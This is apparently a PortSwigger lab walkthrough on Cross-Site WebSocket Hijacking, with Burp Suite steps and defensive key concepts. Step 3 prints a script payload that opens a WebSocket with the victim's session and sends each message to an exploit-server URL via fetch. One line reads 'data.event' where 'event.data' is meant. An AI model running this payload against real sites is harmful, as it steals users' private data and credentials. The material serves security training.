Lab: Cross-Site WebSocket Hijacking (CSWSH)

**Category:** WebSockets
**Difficulty:** Practitioner
**Lab link:** https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking/lab

Overview

This lab's live chat feature establishes a WebSocket connection that relies
solely on the browser's session cookie (sent automatically with the
WebSocket handshake) for authentication — there is no CSRF token or
`Origin` header validation. This makes the handshake vulnerable to
**Cross-Site WebSocket Hijacking**: a malicious page on another origin can
open a WebSocket connection to the vulnerable app using the victim's
existing session, and read the chat history that's pushed back over the
socket (which contains the victim's own PII / chat transcript, used here
to retrieve the victim's "login" history including their password).

Vulnerability Point Identified

- **Endpoint:** WebSocket handshake `GET /chat` (upgraded to `wss://`)

Analysis

1. open the live chat. Send a
   message, then intercept the WebSocket handshake request in Burp Suite.

2. Confirm the handshake carries the session cookie but includes no
   anti-CSRF token, and that the response does not vary based on the
   `Origin` header (try resending with a different `Origin` in Repeater —
   it's still accepted).

  ![alt text](screenshots/2.1.png)

3. Payload for exploit server

<script>
    var ws = new WebSocket('wss://your-websocket-url');
    ws.onopen = function() {
        ws.send("READY");
    };
    ws.onmessage = function(event) {
        fetch('https://your-exploit-server-url/exploit?message='+btoa(data.event));
    };
</script>

4. Store this HTML on the exploit server and deliver it to the victim
   (**Deliver exploit to victim** in the lab UI simulates the victim, who
   has an active session, visiting the malicious page).

5. The victim's browser (with their session cookie) opens the WebSocket to
   the real chat app, which happily authenticates them and streams back
   their private chat history containing their password.
6. Check the exploit server's access log — the exfiltrated chat history
   (including the victim's password) appears in the logged request.Decode it to get the credentials 

 ![alt text](screenshots/2.2.png)

7. Use the recovered password to log in as the victim and complete the
   lab's final objective (typically logging in as `carlos`).

Result

The lab is solved once the victim's credentials are recovered via the
hijacked WebSocket and used to log in. PortSwigger marks the lab as
**Solved**.

![alt text](screenshots/2.3.png)

Key Concepts

- **Cross-Site WebSocket Hijacking (CSWSH):** The WebSocket analog of CSRF
  — cookies are sent automatically on the handshake regardless of origin,
  so missing origin/CSRF validation lets any site ride the victim's
  session.
- **`Origin` header validation is essential:** Servers must explicitly
  check the `Origin` header during the handshake against an allow-list of
  trusted origins; cookies alone are not sufficient authentication for
  cross-origin requests.
- **CSRF tokens apply to WebSockets too:** A token tied to the user's
  session and required at handshake time (not retrievable cross-origin)
  prevents this class of attack.
- **Exploit server workflow:** PortSwigger labs model real-world delivery
  via a separate "exploit server" origin and a simulated victim.
